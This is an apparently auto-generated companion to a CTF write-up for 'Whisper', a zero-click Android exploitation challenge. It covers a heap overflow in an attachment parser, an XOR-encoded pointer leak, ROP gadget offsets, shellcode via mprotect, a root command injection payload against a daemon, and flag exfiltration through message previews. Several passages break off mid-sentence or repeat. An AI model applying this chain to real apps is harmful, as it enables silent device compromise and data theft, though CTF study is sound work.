# Whisper writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-73574E1A6748BBD4`
> Repository: hax1ng/r3ctf-2026-writeups
> Original path: pwn/Whisper.md
> Source: https://github.com/hax1ng/r3ctf-2026-writeups/blob/9fba9f3c4edbdf007c3b05ae0144795728fbf69e/pwn/Whisper.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

The provided files contain a mini messaging service: a backend API/WebSocket server, an Android app called Whisper, a victim Android emulator, and a custom Android system image with some root daemons. The attacker is just a normal user on the messaging backend. The target is the victim account. The important behavior is that when the victim receives an attachment, the Android app automatically downloads and parses it to generate a message preview. No tap is needed, so this is a zero-click attack surface. The app supports several attachment kinds: Most of these native parsers are decoys. The vulnerable one is: The preview result is also very useful for us. Whatever title/subtitle the native parser returns gets posted back to the backend, and since we are in the same conversation, we receive that preview over WebSocket. That means the preview is both a leak channel and a flag exfil channel

## Concept

The provided files contain a mini messaging service: a backend API/WebSocket server, an Android app called Whisper, a victim Android emulator, and a custom Android system image with some root daemons. The attacker is just a normal user on the messaging backend. The target is the victim account. The important behavior is that when the victim receives an attachment, the Android app automatically downloads and parses it to generate a message preview. No tap is needed, so this is a zero-click attack surface. The app supports several attachment kinds: Most of these native parsers are decoys. The vulnerable one is: The preview result is also very useful for us. Whatever title/subtitle the native parser returns gets posted back to the backend, and since we are in the same conversation, we receive that preview over WebSocket. That means the preview is both a leak channel and a flag exfil channel

## Objective

Reproduce the documented solution for Whisper writeup and recover the flag.

## Prerequisites

- The provided files contain a mini messaging service: a backend API/WebSocket server, an Android app called Whisper, a victim Android emulator, and a custom Android system image with some root daemons. The attacker is just a normal user on the messaging backend. The target is the victim account. The important behavior is that when the victim receives an attachment, the Android app automatically dow

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- tl;dr
- Challenge setup in plain English
- First useful bug: `rcard` parser memory corruption
- ASLR problem

## Tools

python, file

## Phases

### analysis: tl;dr

Whisper is a zero-click Android pwn challenge. We send the victim a crafted chat attachment. The victim app automatically previews the attachment, and one native parser has a bug that lets us run code inside the app. From there we talk to a root daemon called whisperd, abuse a command injection bug, and read /flag.txt. Remote flag:

**Expected:** <REDACTED_FLAG>

### analysis: Challenge setup in plain English

The provided files contain a mini messaging service: a backend API/WebSocket server, an Android app called Whisper, a victim Android emulator, and a custom Android system image with some root daemons. The attacker is just a normal user on the messaging backend. The target is the victim account. The important behavior is that when the victim receives an attachment, the Android app automatically downloads and parses it to generate a message preview. No tap is needed, so this is a zero-click attack

**Expected:** imgcard       -> libwhisperimg.so
stickercard   -> libwhispersticker.so
pollcard      -> libwhisperpoll.so
rcard         -> libwhispermedia.so
voicecard     -> libwhispervoice.so
fxcard        -> libwhisperfx.so
...
kind = rcard
library = libwhispermedia.so

### analysis: First useful bug: `rcard` parser memory corruption

The rcard format is simple: The parser reads fieldCount from the file and trusts it too much. Internally it allocates a heap chunk for field entries. Each entry is 16 bytes. Later, in that same chunk, the program stores a small dispatch structure containing a function pointer. The bug is that the parser keeps writing field entries past the end of the entry area, so high-numbered fields overwrite the dispatch structure. The interesting final code path does roughly this: By sending 18 fields, fiel

```c
rdi = *(base + 0x118);
call *(rdi + 0x10);
```

**Expected:** 'RCRD' | u16 version | u32 fieldCount | fields... | trailer

field = u8 tag | u16 length | data[length]
...
call attacker_chosen_address
rdi -> attacker-controlled field-17 buffer

### analysis: ASLR problem

The libraries are PIE, so addresses are randomized. We need a leak before we can jump to useful gadgets. Luckily, the challenge intentionally provides a leak path in the same rcard parser. There is a special trailer path using: That trailer makes the formatter leak bytes from base + 0x130, where the parser has stored the address of an internal formatter function: The bytes are XOR-encoded with a fixed key, then returned as the preview subtitle. Leak card recipe: Decode: This was confirmed locall

**Expected:** magic: 0xc0ffee5e
qword: "WREKLAEF"
...
formatter = libwhispermedia_base + 0x1d780
...
fieldCount = 17
field #16 tag = 8, length = 0
trailer = 0xc0ffee5e + "WREKLAEF"
...
leaked_ptr = subtitle_bytes XOR 0xa7c39e15b6428d7f
libwhispermedia_base = leaked_ptr - 0x1d780

### analysis: Getting code execution cleanly

libwhispermedia.so has a very suspicious planted gadget area. The most important gadgets are: The hijacked call target is the stack pivot: Since rdi points to our field-17 buffer, mov rsp, rdi ; ret turns our attachment data into the ROP stack. The final exploit does this: 1. Write shellcode into libwhispermedia .bss. 2. Resolve libc mprotect using calloc@GOT plus a known offset delta. 3. Call mprotect to make .bss executable. 4. Jump to the shellcode. The shellcode is small and uses raw Linux s

**Expected:** 0x1dda0 / 0x1f400  mov rsp, rdi ; ret
0x1f404            pop rdi ; ret
0x1f40a            pop rsi ; ret
0x1f40c            pop rax ; ret
0x1f40e            pop rcx ; ret
0x1f415            mov rax, [rax] ; ret
0x1f419            add rax, rcx ; ret
0x1f424            jmp rax
0x1f42a            mov [rdi], rax ; ret
0x33061            mov edx, eax ; ret
...
libwhispermedia_base + 0x1dda0

### exploitation: Second useful bug: root command injection in `whisperd`

The Android system image has a root daemon called whisperd. It listens on: It checks that the connecting process is the Whisper app UID, so we cannot call it directly from outside the phone. But after exploiting the parser, our shellcode is running inside the app process, so the UID check passes. The protocol is: whisperd then builds a shell command like this: The tag is placed inside double quotes without escaping. So this tag breaks out and runs our command: The resulting shell command include

```bash
echo "diag[]: " >> /data/local/tmp/whisper_diag.log 2>/dev/null; getprop | grep -i "" | head -n 20
```

**Expected:** /dev/socket/whisperd
...
u32 opcode = 1
u32 tagLen
tag bytes
u32 detailLen
detail bytes
...
"; cat /flag.txt #

### exploitation: Second useful bug: root command injection in `whisperd` (command 2)

The Android system image has a root daemon called whisperd. It listens on: It checks that the connecting process is the Whisper app UID, so we cannot call it directly from outside the phone. But after exploiting the parser, our shellcode is running inside the app process, so the UID check passes. The protocol is: whisperd then builds a shell command like this: The tag is placed inside double quotes without escaping. So this tag breaks out and runs our command: The resulting shell command include

```bash
cat /flag.txt
```

**Expected:** /dev/socket/whisperd
...
u32 opcode = 1
u32 tagLen
tag bytes
u32 detailLen
detail bytes
...
"; cat /flag.txt #

### flag_recovery: Exfiltrating the flag

After reading the whisperd response, the shellcode writes the output into the native result string used by the attachment preview. Then the app continues normally and posts the preview back to the backend. We receive that preview over WebSocket as the attacker. So the whole chain is:

**Expected:** crafted rcard attachment
  -> victim auto-parses it
  -> leak lib base through preview subtitle
  -> send second rcard
  -> hijack parser function pointer
  -> ROP + shellcode inside app process
  -> connect to /dev/socket/whisperd
  -> command injection as root
  -> cat /flag.txt
  -> put flag in preview title
  -> attacker receives preview over WebSocket

### analysis: Remote notes

The challenge landing page only exposed a lease UI. After requesting an instance, it gave a victim handle, but not the backend URL directly. The downloadable APK had this asset: So the attack was run against that backend and the leased victim handle. Example command: The successful remote preview was:

```bash
python3 solution/exploit/exploit.py \
  --base http://vm.ctf2026.r3kapig.com:21802 \
  --victim
```

**Expected:** {"backend":"http://vm.ctf2026.r3kapig.com:21802","ws":"ws://vm.ctf2026.r3kapig.com:21802"}
...
diag[
<REDACTED_FLAG>

## Source

- Repository: `hax1ng/r3ctf-2026-writeups`
- Path: `pwn/Whisper.md`
- Commit: `9fba9f3c4edbdf007c3b05ae0144795728fbf69e`
- URL: https://github.com/hax1ng/r3ctf-2026-writeups/blob/9fba9f3c4edbdf007c3b05ae0144795728fbf69e/pwn/Whisper.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
